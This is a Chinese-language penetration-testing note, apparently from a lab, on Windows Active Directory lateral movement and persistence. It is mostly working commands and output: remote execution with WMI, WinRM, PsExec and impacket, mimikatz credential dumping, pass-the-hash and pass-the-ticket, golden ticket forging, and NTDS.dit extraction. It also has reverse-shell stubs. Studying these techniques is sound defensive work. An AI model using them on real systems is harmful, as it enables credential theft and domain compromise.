# Windows Active Directory 橫向移動實作筆記

> [!abstract] 相關手法與主筆記快速連結
> - [[pass-the-hash#💥 Pass the Hash 與 Overpass the Hash 橫向移動 (pass-the-hash)|Pass the Hash 與 Overpass the Hash]]
> - [[pass-the-ticket#💥 Pass the Ticket 橫向移動 (pass-the-ticket)|Pass the Ticket (PtT)]]
> - [[golden-ticket#💥 Kerberos 黃金票據攻擊 (golden-ticket)|黃金票據 (Golden Ticket) 持久化]]
> - [[dcom-lateral-movement#💥 DCOM 遠端物件呼叫橫向移動 (dcom-lateral-movement)|DCOM 遠端物件呼叫]]
> - [[uac-bypass#💥 Remote UAC 註冊表繞過 (uac-bypass)|Remote UAC 機制與繞過]]
> - [[sebackupprivilege#💥 SeBackupPrivilege 本地提權與憑證轉儲 (sebackupprivilege)|VSS 陰影複製與 NTDS.dit 提取]]
> - 前置與關聯筆記：[[Windows Active Directory 驗證|Windows Active Directory 驗證]]、[[Windows Active Directory 列舉|Windows Active Directory 列舉]]、[[Windows 提權|Windows 提權實作筆記]]

---

# 橫向移動工具
### WMI

> [!tip] 機制說明：[[uac-bypass#💥 Remote UAC 註冊表繞過 (uac-bypass)|Remote UAC 限制說明]]
> [!info]
> - 有 UAC remote restrictions 限制
> - 在本機 Administrators 群組裡，不受限制的只有 : 
>     - Local Administrator（RID 500）
>     - Domain user 
> - Local admin（非 Administrator）權限會被過濾（沒有完整管理員權限）
- wmic（舊版）

    ```cmd
    wmic /node:192.168.50.73 /user:jen /password:Nexus123! process call create "calc"
    ```
    > [!info]
    > - `/node:` 目標機器
    > - `/user:jen` 為 Domain user（不受 UAC remote restrictions 限制），且為目標機器的 Administrators 群組成員
    > - `"calc"` 執行指令
    ```cmd
    C:\Users\jeff>wmic /node:192.168.50.73 /user:jen /password:Nexus123! process call create "calc"
    Executing (Win32_Process)->Create()
    Method execution successful.
    Out Parameters:
    instance of __PARAMETERS
    {
            ProcessId = 5772;
            ReturnValue = 0;
    };
    ```
- Powershell（新版）

    ```powershell
    $username = 'jen';
    $password = 'Nexus123!';
    $secureString = ConvertTo-SecureString $password -AsPlaintext -Force;
    $credential = New-Object System.Management.Automation.PSCredential $username, $secureString;
    $options = New-CimSessionOption -Protocol DCOM
    $session = New-CimSession -ComputerName 192.168.131.73 -Credential $credential -SessionOption $options 
    $command = 'calc';
    Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine =$Command};
    ```
    ```powershell
    PS C:\Users\jeff\Desktop> powershell -ep bypass
    Windows PowerShell
    Copyright (C) Microsoft Corporation. All rights reserved.

    Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

    PS C:\Users\jeff\Desktop> .\wmi.ps1

    ProcessId ReturnValue PSComputerName
    --------- ----------- --------------
         3844           0 192.168.131.73
    ```
> [!info]
> `calc` 可以換成 reverse shell `powershell -e <base64>`

- wmiexec

    ```bash
    impacket-wmiexec jen:'Nexus123!'@192.168.131.72
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-wmiexec jen:'Nexus123!'@192.168.131.72
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] SMBv3.0 dialect used
    [!] Launching semi-interactive shell - Careful what you execute
    [!] Press help for extra shell commands
    C:\>.
    ```

### WinRM
> [!info]
> - 不受 UAC remote restrictions 限制
> - 只要是 Administrators 群組成員都可以執行
- winrs

    ```powershell
    winrs -r:files04 -u:jen -p:Nexus123!  "cmd /c hostname & whoami"
    ```
    > [!info]
    > `-r:` 目標機器
    ```powershell
    C:\Users\jeff>winrs -r:files04 -u:jen -p:Nexus123!  "cmd /c hostname & whoami"
    FILES04
    corp\jen
    ```
- PowerShell remoting（New-PSSession）

    ```powershell
    $username = 'jen';
    $password = 'Nexus123!';
    $secureString = ConvertTo-SecureString $password -AsPlaintext -Force;
    $credential = New-Object System.Management.Automation.PSCredential $username, $secureString;

    New-PSSession -ComputerName 192.168.131.73 -Credential $credential
    ```
    ```powershell
    PS C:\Users\jeff\Desktop> $username = 'jen';
    PS C:\Users\jeff\Desktop> $password = 'Nexus123!';
    PS C:\Users\jeff\Desktop> $secureString = ConvertTo-SecureString $password -AsPlaintext -Force;
    PS C:\Users\jeff\Desktop> $credential = New-Object System.Management.Automation.PSCredential $username, $secureString;
    PS C:\Users\jeff\Desktop>
    PS C:\Users\jeff\Desktop> New-PSSession -ComputerName 192.168.131.73 -Credential $credential

     Id Name            ComputerName    ComputerType    State         ConfigurationName     Availability
     -- ----            ------------    ------------    -----         -----------------     ------------
      2 WinRM2          192.168.131.73  RemoteMachine   Opened        Microsoft.PowerShell     Available


    PS C:\Users\jeff\Desktop> Enter-PSSession 2
    [192.168.131.73]: PS C:\Users\jen\Documents>
    ```
- evil-winrm

    ```bash
    evil-winrm -i 192.168.131.73 -u jen -p 'Nexus123!'
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ evil-winrm -i 192.168.131.73 -u jen -p 'Nexus123!'

    Evil-WinRM shell v3.7

    Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

    Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

    Info: Establishing connection to remote endpoint
    *Evil-WinRM* PS C:\Users\jen\Documents> 
    ```

### PsExec
> [!info]
> 有 UAC remote restrictions 限制
- [PsExec64.exe](https://learn.microsoft.com/zh-tw/sysinternals/downloads/psexec)

    ```powershell
    .\PsExec64.exe -i \\FILES04 -u corp\jen -p Nexus123! cmd
    ```
    ```powershell
    PS C:\Tools\SysinternalsSuite> .\PsExec64.exe -i  \\FILES04 -u corp\jen -p Nexus123! cmd

    PsExec v2.4 - Execute processes remotely
    Copyright (C) 2001-2022 Mark Russinovich
    Sysinternals - www.sysinternals.com


    Microsoft Windows [Version 10.0.20348.169]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32>
    ```
- psexec

    ```bash
    impacket-psexec jen:'Nexus123!'@192.168.131.73
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-psexec jen:'Nexus123!'@192.168.131.73
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Requesting shares on 192.168.131.73.....
    [*] Found writable share ADMIN$
    [*] Uploading file VCklielY.exe
    [*] Opening SVCManager on 192.168.131.73.....
    [*] Creating service bXcy on 192.168.131.73.....
    [*] Starting service bXcy.....
    [!] Press help for extra shell commands
    Microsoft Windows [Version 10.0.20348.169]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32>
    ```
### Pass the Hash

> [!tip] 延伸閱讀：[[pass-the-hash#💥 Pass the Hash 與 Overpass the Hash 橫向移動 (pass-the-hash)|Pass the Hash 與 Overpass the Hash 橫向移動]]
```bash
impacket-wmiexec -hashes :2892d26cdf84d7a70e2eb3b9f05c425e Administrator@192.168.131.72
```
```bash
impacket-smbexec -hashes :2892d26cdf84d7a70e2eb3b9f05c425e Administrator@192.168.131.72
```
```bash
impacket-psexec -hashes :2892d26cdf84d7a70e2eb3b9f05c425e Administrator@192.168.131.72
```
```bash
evil-winrm -i 192.168.131.72 -u Administrator -H 2892d26cdf84d7a70e2eb3b9f05c425e
```

### Overpass the Hash

> [!tip] 延伸閱讀：[[pass-the-hash#2. Overpass the Hash (Pass the Key) 利用|Overpass the Hash (Pass the Key)]]
> [!info]
> 使用 NTLM hash 向 KDC 申請 Kerberos ticket（TGT、TGS）
- mimikaz

    ```powershell
    mimikatz # privilege::debug
    Privilege '20' OK
    mimikatz # sekurlsa::logonpasswords

    ...
    Authentication Id : 0 ; 1142030 (00000000:00116d0e)
    Session           : Interactive from 0
    User Name         : jen
    Domain            : CORP
    Logon Server      : DC1
    Logon Time        : 2/27/2023 7:43:20 AM
    SID               : S-1-5-21-1987370270-658905905-1781884369-1124
            msv :
             [00000003] Primary
             * Username : jen
             * Domain   : CORP
             * NTLM     : 369def79d8372408bf6e93364cc93075
             * SHA1     : faf35992ad0df4fc418af543e5f4cb08210830d4
             * DPAPI    : ed6686fedb60840cd49b5286a7c08fa4
            tspkg :
            wdigest :
             * Username : jen
             * Domain   : CORP
             * Password : (null)
            kerberos :
             * Username : jen
             * Domain   : CORP.COM
             * Password : (null)
            ssp :
            credman :
    ...
    ```
    ```powershell
    sekurlsa::pth /user:jen /domain:corp.com /ntlm:369def79d8372408bf6e93364cc93075 /run:powershell
    ```
    ```powershell
    mimikatz # sekurlsa::pth /user:jen /domain:corp.com /ntlm:369def79d8372408bf6e93364cc93075 /run:powershell 
    user    : jen
    domain  : corp.com
    program : powershell
    impers. : no
    NTLM    : 369def79d8372408bf6e93364cc93075
      |  PID  8716
      |  TID  8348
      |  LSA Process is now R/W
      |  LUID 0 ; 16534348 (00000000:00fc4b4c)
      \_ msv1_0   - data copy @ 000001F3D5C69330 : OK !
      \_ kerberos - data copy @ 000001F3D5D366C8
       \_ des_cbc_md4       -> null
       \_ des_cbc_md4       OK
       \_ des_cbc_md4       OK
       \_ des_cbc_md4       OK
       \_ des_cbc_md4       OK
       \_ des_cbc_md4       OK
       \_ des_cbc_md4       OK
       \_ *Password replace @ 000001F3D5C63B68 (32) -> null
    ```
    > [!info]
    > - 用 NTLM hash 建立一個 NTLM session（會跳出新的 powershell session）
    > - 一開始還不會有任何 Kerberos ticket
    ```powershell
    PS C:\Windows\system32> klist

    Current LogonId is 0:0x1583ae

    Cached Tickets: (0)
    ```
    > [!info]
    > - 使用 NTLM session 讀取其他 Domain 服務（SPN）
    > - 以 NTLM hash 向 KDC 發出驗證請求，取得 TGT、TGS
    ```powershell
    PS C:\Windows\system32> net use \\files04
    The command completed successfully.

    PS C:\Windows\system32> klist

    Current LogonId is 0:0x17239e

    Cached Tickets: (2)

    #0>     Client: jen @ CORP.COM
            Server: krbtgt/CORP.COM @ CORP.COM
            KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
            Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize
            Start Time: 2/27/2023 5:27:28 (local)
            End Time:   2/27/2023 15:27:28 (local)
            Renew Time: 3/6/2023 5:27:28 (local)
            Session Key Type: RSADSI RC4-HMAC(NT)
            Cache Flags: 0x1 -> PRIMARY
            Kdc Called: DC1.corp.com

    #1>     Client: jen @ CORP.COM
            Server: cifs/files04 @ CORP.COM
            KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
            Ticket Flags 0x40a10000 -> forwardable renewable pre_authent name_canonicalize
            Start Time: 2/27/2023 5:27:28 (local)
            End Time:   2/27/2023 15:27:28 (local)
            Renew Time: 3/6/2023 5:27:28 (local)
            Session Key Type: AES-256-CTS-HMAC-SHA1-96
            Cache Flags: 0
            Kdc Called: DC1.corp.com
    ```
    > [!info]
    > - `#0` 為 TGT（`Server：krbtgt`）
    > - `#1` 為 TGS（`Server：cifs/files04`）
    ```powershell
    PS C:\tools\SysinternalsSuite> .\PsExec.exe \\files04 cmd

    PsExec v2.4 - Execute processes remotely
    Copyright (C) 2001-2022 Mark Russinovich
    Sysinternals - www.sysinternals.com


    Microsoft Windows [Version 10.0.20348.169]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32>whoami
    corp\jen

    C:\Windows\system32>hostname
    FILES04
    ```
    > [!info]
    > 直接使用 Kerberos ticket 來橫向

- Rubeus

    ```powershell
    .\Rubeus.exe asktgt /user:jen /rc4:369def79d8372408bf6e93364cc93075 /domain:corp.com /ptt
    ```
    ```powershell
    PS C:\Users\jeff\Desktop> .\Rubeus.exe asktgt /user:jen /rc4:369def79d8372408bf6e93364cc93075 /domain:corp.com /ptt

       ______        _
      (_____ \      | |
       _____) )_   _| |__  _____ _   _  ___
      |  __  /| | | |  _ \| ___ | | | |/___)
      | |  \ \| |_| | |_) ) ____| |_| |___ |
      |_|   |_|____/|____/|_____)____/(___/

      v1.6.4

    [*] Action: Ask TGT

    [*] Using rc4_hmac hash: 369def79d8372408bf6e93364cc93075
    [*] Building AS-REQ (w/ preauth) for: 'corp.com\jen'
    [+] TGT request successful!
    [*] base64(ticket.kirbi):

          ..........

    [+] Ticket successfully imported!

      ServiceName           :  krbtgt/corp.com
      ServiceRealm          :  CORP.COM
      UserName              :  jen
      UserRealm             :  CORP.COM
      StartTime             :  4/11/2026 4:09:04 AM
      EndTime               :  4/11/2026 2:09:04 PM
      RenewTill             :  4/18/2026 4:09:04 AM
      Flags                 :  name_canonicalize, pre_authent, initial, renewable, forwardable
      KeyType               :  rc4_hmac
      Base64(key)           :  /gfZ+8aFa8yiGwncKyNIAA==
    ```
    ```powershell
    PS C:\Users\jeff\Desktop> klist

    Current LogonId is 0:0xfe641

    Cached Tickets: (1)

    #0>     Client: jen @ CORP.COM
            Server: krbtgt/corp.com @ CORP.COM
            KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
            Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize
            Start Time: 4/11/2026 4:09:04 (local)
            End Time:   4/11/2026 14:09:04 (local)
            Renew Time: 4/18/2026 4:09:04 (local)
            Session Key Type: RSADSI RC4-HMAC(NT)
            Cache Flags: 0x1 -> PRIMARY
            Kdc Called:
    ```
    ```powershell
    PS C:\Tools\SysinternalsSuite> .\PsExec.exe \\files04 cmd

    PsExec v2.4 - Execute processes remotely
    Copyright (C) 2001-2022 Mark Russinovich
    Sysinternals - www.sysinternals.com


    Microsoft Windows [Version 10.0.20348.169]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32>whoami
    corp\jen

    C:\Windows\system32>hostname
    FILES04
    ```
    
- impacket-getTGT

    ```bash
    ┌──(kali㉿kali)-[~/Downloads]
    └─$ impacket-getTGT -dc-ip 192.168.131.70 corp.com/jen -hashes :369def79d8372408bf6e93364cc93075
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Saving ticket in jen.ccache

    ┌──(kali㉿kali)-[~/Downloads]
    └─$ export KRB5CCNAME=jen.ccache
    ```
    ```bash
    ┌──(root㉿kali)-[/home/kali/Downloads]
    └─# echo "192.168.131.73 FILES04.corp.com FILES04" >> /etc/hosts
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Downloads]
    └─$ impacket-psexec -dc-ip 192.168.131.70 corp.com/jen@FILES04 -k -no-pass                      
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Requesting shares on FILES04.....
    [*] Found writable share ADMIN$
    [*] Uploading file GSJwQhST.exe
    [*] Opening SVCManager on FILES04.....
    [*] Creating service uqJb on FILES04.....
    [*] Starting service uqJb.....
    [!] Press help for extra shell commands
    Microsoft Windows [Version 10.0.20348.169]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32> whoami
    nt authority\system

    C:\Windows\system32> hostname
    FILES04
    ```
    > [!info]
    > - 直接 `impacket-psexec -dc-ip 192.168.131.70 corp.com/jen@192.168.131.73 -k -no-pass` 會失敗，KDC Kerberos 驗證只吃 FQDN / hostname
    > - 一定要將 `FILES04` 加到 `/etc/hosts`
    
### Pass the Ticket

> [!tip] 延伸閱讀：[[pass-the-ticket#💥 Pass the Ticket 橫向移動 (pass-the-ticket)|Pass the Ticket 橫向移動]]
> [!info]
> 直接偷取 Kerberos ticket（TGT / TGS）使用（不經過 KDC）
```powershell
PS C:\Windows\system32> whoami
corp\jen
PS C:\Windows\system32> ls \\web04\backup
ls : Access to the path '\\web04\backup' is denied.
At line:1 char:1
+ ls \\web04\backup
+ ~~~~~~~~~~~~~~~~~
    + CategoryInfo          : PermissionDenied: (\\web04\backup:String) [Get-ChildItem], UnauthorizedAccessException
    + FullyQualifiedErrorId : DirUnauthorizedAccessError,Microsoft.PowerShell.Commands.GetChildItemCommand
```
```powershell
sekurlsa::tickets /export
```
```powershell
mimikatz #privilege::debug
Privilege '20' OK

mimikatz #sekurlsa::tickets /export

Authentication Id : 0 ; 2037286 (00000000:001f1626)
Session           : Batch from 0
User Name         : dave
Domain            : CORP
Logon Server      : DC1
Logon Time        : 9/14/2022 6:24:17 AM
SID               : S-1-5-21-1987370270-658905905-1781884369-1103

         * Username : dave
         * Domain   : CORP.COM
         * Password : (null)

        Group 0 - Ticket Granting Service

        Group 1 - Client Ticket ?

        Group 2 - Ticket Granting Ticket
         [00000000]
           Start/End/MaxRenew: 9/14/2022 6:24:17 AM ; 9/14/2022 4:24:17 PM ; 9/21/2022 6:24:17 AM
           Service Name (02) : krbtgt ; CORP.COM ; @ CORP.COM
           Target Name  (02) : krbtgt ; CORP ; @ CORP.COM
           Client Name  (01) : dave ; @ CORP.COM ( CORP )
           Flags 40c10000    : name_canonicalize ; initial ; renewable ; forwardable ;
           Session Key       : 0x00000012 - aes256_hmac
             f0259e075fa30e8476836936647cdabc719fe245ba29d4b60528f04196745fe6
           Ticket            : 0x00000012 - aes256_hmac       ; kvno = 2        [...]
           * Saved to file [0;1f1626]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi !
...
```
```powershell
PS C:\Tools> dir *.kirbi


    Directory: C:\Tools


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        9/14/2022   6:24 AM           1561 [0;12bd0]-0-0-40810000-dave@cifs-web04.kirbi
-a----        9/14/2022   6:24 AM           1505 [0;12bd0]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi
-a----        9/14/2022   6:24 AM           1561 [0;1c6860]-0-0-40810000-dave@cifs-web04.kirbi
-a----        9/14/2022   6:24 AM           1505 [0;1c6860]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi
-a----        9/14/2022   6:24 AM           1561 [0;1c7bcc]-0-0-40810000-dave@cifs-web04.kirbi
-a----        9/14/2022   6:24 AM           1505 [0;1c7bcc]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi
-a----        9/14/2022   6:24 AM           1561 [0;1c933d]-0-0-40810000-dave@cifs-web04.kirbi
-a----        9/14/2022   6:24 AM           1505 [0;1c933d]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi
-a----        9/14/2022   6:24 AM           1561 [0;1ca6c2]-0-0-40810000-dave@cifs-web04.kirbi
-a----        9/14/2022   6:24 AM           1505 [0;1ca6c2]-2-0-40c10000-dave@krbtgt-CORP.COM.kirbi
...
```
```powershell
kerberos::ptt [0;12bd0]-0-0-40810000-dave@cifs-web04.kirbi
```
```powershell
mimikatz # kerberos::ptt [0;12bd0]-0-0-40810000-dave@cifs-web04.kirbi

* File: '[0;12bd0]-0-0-40810000-dave@cifs-web04.kirbi': OK
```
```powershell
PS C:\Tools> klist

Current LogonId is 0:0x13bca7

Cached Tickets: (1)

#0>     Client: dave @ CORP.COM
        Server: cifs/web04 @ CORP.COM
        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
        Ticket Flags 0x40810000 -> forwardable renewable name_canonicalize
        Start Time: 9/14/2022 5:31:32 (local)
        End Time:   9/14/2022 15:31:13 (local)
        Renew Time: 9/21/2022 5:31:13 (local)
        Session Key Type: AES-256-CTS-HMAC-SHA1-96
        Cache Flags: 0
        Kdc Called:
```
```powershell
PS C:\Tools> ls \\web04\backup


    Directory: \\web04\backup


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        9/13/2022   2:52 AM              0 backup_schemata.txt
```
> [!info]
> - 比較
>
>     | 技術 | 拿什麼 | 是否登入KDC | 本質 |
>     | -------- | -------- | -------- | -------- |
>     | Pass the Hash | NTLM hash | ❌ | 直接冒充登入 |
>     | Overpass the Hash | NTLM hash | ✅ | 用 hash 申請 TGT |
>     | Pass the Ticket | Kerberos ticket | ❌（已拿票） | 直接重放票證 |
>     
> - 橫向移動時：
>
>     | 類型 | 用途 |
>     | -------- | -------- |
>     | TGT | 用來「申請」各種服務票 |
>     | TGS | 真正用來存取服務（橫向） |
>     
> - OPtH / PtT 如果只有 TGT，Windows 會自動用 TGT 去換 TGS，以存取服務

### DCOM

> [!tip] 延伸閱讀：[[dcom-lateral-movement#💥 DCOM 遠端物件呼叫橫向移動 (dcom-lateral-movement)|DCOM 遠端物件呼叫橫向移動]]
```powershell
$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","192.168.50.73"))
$dcom.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c calc","7")
```
```powershell
$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","192.168.50.73"))
$dcom.Document.ActiveView.ExecuteShellCommand("powershell",$null,"powershell -e JABjAGwAaQBlAG4......","7")
```
> [!info]
> - `GetTypeFromProgID` 設定目標主機 ip
> - `ExecuteShellCommand` 執行指令

# Active Directory 持久化
### Golden Ticket

> [!tip] 延伸閱讀：[[golden-ticket#💥 Kerberos 黃金票據攻擊 (golden-ticket)|Kerberos 黃金票據攻擊]]
> [!info]
> - 取得 Domain admins 權限後，登入 DC 抓取 NTLM hash（mimikaz）
> - 使用 krbtgt 的 NTLM hash 偽造 TGT
```powershell
lsadump::lsa /patch
```
```powershell
# Domain controller

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # lsadump::lsa /patch
Domain : CORP / S-1-5-21-1987370270-658905905-1781884369

RID  : 000001f4 (500)
User : Administrator
LM   :
NTLM : 2892d26cdf84d7a70e2eb3b9f05c425e

RID  : 000001f5 (501)
User : Guest
LM   :
NTLM :

RID  : 000001f6 (502)
User : krbtgt
LM   :
NTLM : 1693c6cefafffc7af11ef34d1c788f47
...
```
```powershell
C:\Tools\SysinternalsSuite>whoami
corp\jen

C:\Tools\SysinternalsSuite>.\PsExec64.exe \\DC1 cmd

PsExec v2.4 - Execute processes remotely
Copyright (C) 2001-2022 Mark Russinovich
Sysinternals - www.sysinternals.com

Couldn't access DC1:
Access is denied.
```
```powershell
mimikatz # privilege::debug
Privilege '20' OK

mimikatz # kerberos::purge
Ticket(s) purge for current session is OK
```
> [!info]
> `kerberos::purge` 清除現有的 Kerberos ticket
```powershell
mimikatz # kerberos::golden /user:jen /domain:corp.com /sid:S-1-5-21-1987370270-658905905-1781884369 /krbtgt:1693c6cefafffc7af11ef34d1c788f47 /ptt
User      : jen
Domain    : corp.com (CORP)
SID       : S-1-5-21-1987370270-658905905-1781884369
User Id   : 500    
Groups Id : *513 512 520 518 519
ServiceKey: 1693c6cefafffc7af11ef34d1c788f47 - rc4_hmac_nt
Lifetime  : 9/16/2022 2:15:57 AM ; 9/13/2032 2:15:57 AM ; 9/13/2032 2:15:57 AM
-> Ticket : ** Pass The Ticket **

 * PAC generated
 * PAC signed
 * EncTicketPart generated
 * EncTicketPart encrypted
 * KrbCred generated

Golden ticket for 'jen @ corp.com' successfully submitted for current session

mimikatz # misc::cmd
Patch OK for 'cmd.exe' from 'DisableCMD' to 'KiwiAndCMD' @ 00007FF665F1B800
```
> [!info]
> `misc::cmd` 開一個新的 cmd.exe（也可以直接 exit）
```powershell
C:\Tools>whoami
corp\jen

C:\Tools>klist

Current LogonId is 0:0x286f1b

Cached Tickets: (1)

#0>     Client: jen @ corp.com
        Server: krbtgt/corp.com @ corp.com
        KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
        Ticket Flags 0x40e00000 -> forwardable renewable initial pre_authent
        Start Time: 4/11/2026 10:33:12 (local)
        End Time:   4/8/2036 10:33:12 (local)
        Renew Time: 4/8/2036 10:33:12 (local)
        Session Key Type: RSADSI RC4-HMAC(NT)
        Cache Flags: 0x1 -> PRIMARY
        Kdc Called:

C:\Tools>.\SysinternalsSuite\PsExec.exe \\dc1 cmd

PsExec v2.4 - Execute processes remotely
Copyright (C) 2001-2022 Mark Russinovich
Sysinternals - www.sysinternals.com


Microsoft Windows [Version 10.0.20348.887]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```
```powershell
C:\Windows\system32>ipconfig

Windows IP Configuration


Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . :
   Link-local IPv6 Address . . . . . : fe80::5cd4:aacd:705a:3289%14
   IPv4 Address. . . . . . . . . . . : 192.168.50.70
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 192.168.50.254

C:\Windows\system32>whoami
corp\jen

C:\Windows\system32>whoami /groups

GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                          Attributes    
=========================================== ================ ============================================ ===============================================================
Everyone                                    Well-known group S-1-1-0                                      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                      Alias            S-1-5-32-544                                 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Users                               Alias            S-1-5-32-545                                 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11                                     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15                                     Mandatory group, Enabled by default, Enabled group
CORP\Domain Admins                          Group            S-1-5-21-1987370270-658905905-1781884369-512 Mandatory group, Enabled by default, Enabled group
CORP\Group Policy Creator Owners            Group            S-1-5-21-1987370270-658905905-1781884369-520 Mandatory group, Enabled by default, Enabled group
CORP\Schema Admins                          Group            S-1-5-21-1987370270-658905905-1781884369-518 Mandatory group, Enabled by default, Enabled group
CORP\Enterprise Admins                      Group            S-1-5-21-1987370270-658905905-1781884369-519 Mandatory group, Enabled by default, Enabled group
CORP\Denied RODC Password Replication Group Alias            S-1-5-21-1987370270-658905905-1781884369-572 Mandatory group, Enabled by default, Enabled group, Local Group
Mandatory Label\High Mandatory Level        Label            S-1-16-12288
```
> [!info]
> `psexec.exe \\192.168.50.70 cmd` 使用 IP 位址會強制執行 NTLM 驗證，會失敗

### Shadow Copies

> [!tip] 延伸閱讀：[[sebackupprivilege#💥 SeBackupPrivilege 本地提權與憑證轉儲 (sebackupprivilege)|SeBackupPrivilege 本地提權與憑證轉儲]]
> [!info]
> - 使用 vshadow.exe 來建立磁碟快照，並複製其中的 NTDS.dit（加密的 AD database）
> - 使用 secretsdump 讀取 NTDS.dit，並從註冊表的 hklm\system 提取 key，用來解密
```powershell
C:\Tools>vshadow.exe -nw -p  C:

VSHADOW.EXE 3.0 - Volume Shadow Copy sample client.
Copyright (C) 2005 Microsoft Corporation. All rights reserved.


(Option: No-writers option detected)
(Option: Create shadow copy set)
- Setting the VSS context to: 0x00000010
Creating shadow set {f7f6d8dd-a555-477b-8be6-c9bd2eafb0c5} ...
- Adding volume \\?\Volume{bac86217-0fb1-4a10-8520-482676e08191}\ [C:\] to the shadow set...
Creating the shadow (DoSnapshotSet) ...
(Waiting for the asynchronous operation to finish...)
Shadow copy set succesfully created.

List of created shadow copies:


Querying all shadow copies with the SnapshotSetID {f7f6d8dd-a555-477b-8be6-c9bd2eafb0c5} ...

* SNAPSHOT ID = {c37217ab-e1c4-4245-9dfe-c81078180ae5} ...
   - Shadow copy Set: {f7f6d8dd-a555-477b-8be6-c9bd2eafb0c5}
   - Original count of shadow copies = 1
   - Original Volume name: \\?\Volume{bac86217-0fb1-4a10-8520-482676e08191}\ [C:\]
   - Creation Time: 9/19/2022 4:31:51 AM
   - Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2
   - Originating machine: DC1.corp.com
   - Service machine: DC1.corp.com
   - Not Exposed
   - Provider id: {b5946137-7b9f-4925-af80-51abd60b20d5}
   - Attributes:  Auto_Release No_Writers Differential


Snapshot creation done.
```
```powershell
C:\Tools>copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\windows\ntds\ntds.dit c:\ntds.dit.bak
   1 file(s) copied.
```
```powershell
C:\>reg save hklm\system c:\system.bak
The operation completed successfully.
```
```bash
kali@kali:~$ impacket-secretsdump -ntds ntds.dit.bak -system system.bak LOCAL
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Target system bootKey: 0xbbe6040ef887565e9adb216561dc0620
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 98d2b28135d3e0d113c4fa9d965ac533
[*] Reading and decrypting hashes from ntds.dit.bak
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2892d26cdf84d7a70e2eb3b9f05c425e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC1$:1000:aad3b435b51404eeaad3b435b51404ee:eda4af1186051537c77fa4f53ce2fe1a:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:1693c6cefafffc7af11ef34d1c788f47:::

.................
```

---

## 🔗 資料來源 (References)
- [HackMD 原始筆記 - Windows Active Directory 橫向移動](https://hackmd.io/@5JVAxiEFSz-M2n3hGZoxgQ/SJXna-e3Zl)
